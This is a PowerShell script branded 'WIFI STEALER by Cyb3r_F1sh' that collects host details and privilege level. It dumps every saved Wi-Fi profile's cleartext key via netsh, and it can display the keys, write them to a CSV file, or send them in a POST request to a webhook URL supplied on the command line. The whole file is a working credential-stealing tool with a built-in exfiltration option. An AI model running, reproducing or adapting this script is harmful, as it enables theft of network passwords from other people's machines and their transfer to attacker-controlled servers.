# ------ Flags ------
[CmdletBinding()]
param(
    [switch]$Show,
    [switch]$Save,
    [string]$Webhook,
    [switch]$Help
)

[Console]::CursorVisible = $false
[Console]::OutputEncoding = [Text.Encoding]::UTF8
Clear-Host

$art = @(
" __      __.__  _____.__  _________ __                .__",               
"/  \    /  \__|/ ____\__|/   _____//  |_  ____ _____  |  |  ___________",
"\   \/\/   /  \   __\|  |\_____  \\   __\/ __ \\__  \ |  | _/ __ \_  __ \",
" \        /|  ||  |  |  |/        \|  | \  ___/ / __ \|  |_\  ___/|  | \/",
"  \__/\  / |__||__|  |__/_______  /|__|  \___  >____  /____/\___  >__|",   
"       \/                       \/           \/     \/          \/",
"                                                                  ",        
"     [ WIFI STEALER by Cyb3r_F1sh ]      "

)

$colors = @('Green','Green','Green','Green','Green','Green','Green','Green')
for ($i = 0; $i -lt $art.Count; $i++) {
    Write-Host $art[$i] -ForegroundColor $colors[$i]
    Start-Sleep -Milliseconds 50
}
Write-Host ""

function Spin {
    param([string]$Msg, [int]$Ms = 600)
    $spin = [char[]]'|/-\'
    Write-Host -NoNewline "  [" -ForegroundColor Green
    Write-Host -NoNewline " " -ForegroundColor Green
    Write-Host -NoNewline "] $Msg " -ForegroundColor Green
    $end = (Get-Date).AddMilliseconds($Ms); $i = 0
    while ((Get-Date) -lt $end) {
        Write-Host -NoNewline "$($spin[$i++ % 4])`b" -ForegroundColor Green
        Start-Sleep -Milliseconds 80
    }
    Write-Host "`r  [" -NoNewline -ForegroundColor Green
    Write-Host "+" -NoNewline -ForegroundColor Green
    Write-Host "] $Msg DONE   " -ForegroundColor Green
}

# ------ Help message ------
if ($Help -or $PSBoundParameters.Count -eq 0) {
    Write-Host "Usage: .\WifiSteal.ps1 [-Show] [-Save] [-Webhook <url>] [-Help]"
    Write-Host ""
    Write-Host "Options:"
    Write-Host "  -Show       Display the results in the console."
    Write-Host "  -Save       Save the results to a CSV file named 'WifiProfiles.csv'."
    Write-Host "  -Webhook    Send the results to a specified webhook URL."
    Write-Host "  -Help       Show this help message."
    return
}

Spin "Initializing..." 300
Write-Host ""

# ------ Informations ------
Spin "Gathering system information..." 300
Write-Host ""
$computer = $env:COMPUTERNAME; $user = $env:USERNAME
$os = Get-CimInstance Win32_OperatingSystem
$domain = if ((Get-CimInstance Win32_ComputerSystem).PartOfDomain) { "Domain: $((Get-CimInstance Win32_ComputerSystem).Domain)" } else { "Workgroup: $((Get-CimInstance Win32_ComputerSystem).Domain)" }
$priv = if (([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) { "Yes" } else { "No" }
Write-Host "  | Computer:   $computer"
Write-Host "  | User:       $user"
Write-Host "  | OS:         $($os.Caption) $($os.OSArchitecture)"
Write-Host "  | Domain:     $domain"
Write-Host "  | Privileges: $priv"
Write-Host ""

Spin "Reading profiles..." 300
Write-Host ""

$profiles = netsh.exe wlan show profiles |
    Select-String '^\s+[^:]+:\s(.+)$' |
    ForEach-Object { $_.Matches[0].Groups[1].Value }

$results = foreach ($profil in $profiles) {
    $details = netsh.exe wlan show profile name="$profil" key=clear

    $security = $details |
        Select-String '^\s+(Authentification|Authentication)\s+:\s(.+)$' |
        ForEach-Object { $_.Matches[0].Groups[2].Value.Trim() } |
        Select-Object -Unique

    $key = $details |
        Select-String '^\s+(Contenu de la clé|Key Content)\s+:\s(.+)$' |
        ForEach-Object { $_.Matches[0].Groups[2].Value }

    [pscustomobject]@{
        Profile = $profil
        Security = $security -join ', '
        Key = $key
        Length = $key.Length
    }
}

Spin "Processing results..." 300
Write-Host ""

if ($Show) {
    $results | Select-Object Profile, Security, Length, Key  | Format-Table -AutoSize -Wrap
}

if ($Save) {
    $results | Export-Csv -Path "WifiProfiles.csv" -NoTypeInformation -Encoding UTF8
}

if ($Webhook) {
    $body = @{ results = $results  } | ConvertTo-Json
    $null = Invoke-RestMethod -Uri $Webhook -Body $body -ContentType 'application/json' -Method POST
}
